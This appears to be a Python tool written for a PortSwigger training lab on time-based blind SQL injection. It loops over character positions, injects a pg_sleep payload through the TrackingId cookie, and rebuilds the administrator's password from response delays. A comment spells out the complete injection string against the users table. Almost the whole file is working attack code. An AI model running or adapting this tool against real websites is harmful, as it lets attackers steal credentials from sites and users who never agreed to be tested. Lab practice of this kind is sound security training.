"""
Blind SQLi brute-force tool for PortSwigger Lab 15
(Blind SQL injection with time delays and information retrieval,
PostgreSQL-style pg_sleep).

Condition is TRUE when the response takes noticeably longer than the
baseline (pg_sleep(5) vs pg_sleep(0)).
"""
import requests
import string

CHARSET = string.ascii_lowercase + string.digits
DELAY_THRESHOLD_SECONDS = 4.5


def main():
    url = input("Input URL: ").strip()
    template = input(
        "Input cookie template "
        "(use {i} for position and {char} for the tested char): "
    ).strip()
    # Example:
    # (YOUR-COOKIE)'||(SELECT CASE WHEN SUBSTRING(password,{i},1)='{char}' THEN pg_sleep(5) ELSE pg_sleep(0) END FROM users WHERE username='administrator')--

    session = requests.Session()
    password = ""

    print("Brute forcing...")
    for i in range(1, 50):
        found = False
        for char in CHARSET:
            cookies = {"TrackingId": template.format(i=i, char=char)}
            try:
                response = session.get(url, cookies=cookies, timeout=10)
                elapsed = response.elapsed.total_seconds()
            except requests.exceptions.Timeout:
                elapsed = 10.0  # treat a hard timeout as a hit too

            if elapsed >= DELAY_THRESHOLD_SECONDS:
                password += char
                print(f"[{i}] found '{char}' -> password so far: {password}")
                found = True
                break

        if not found:
            print("No more characters matched. Done.")
            break

    print(f"\nPassword = {password}")


if __name__ == "__main__":
    main()
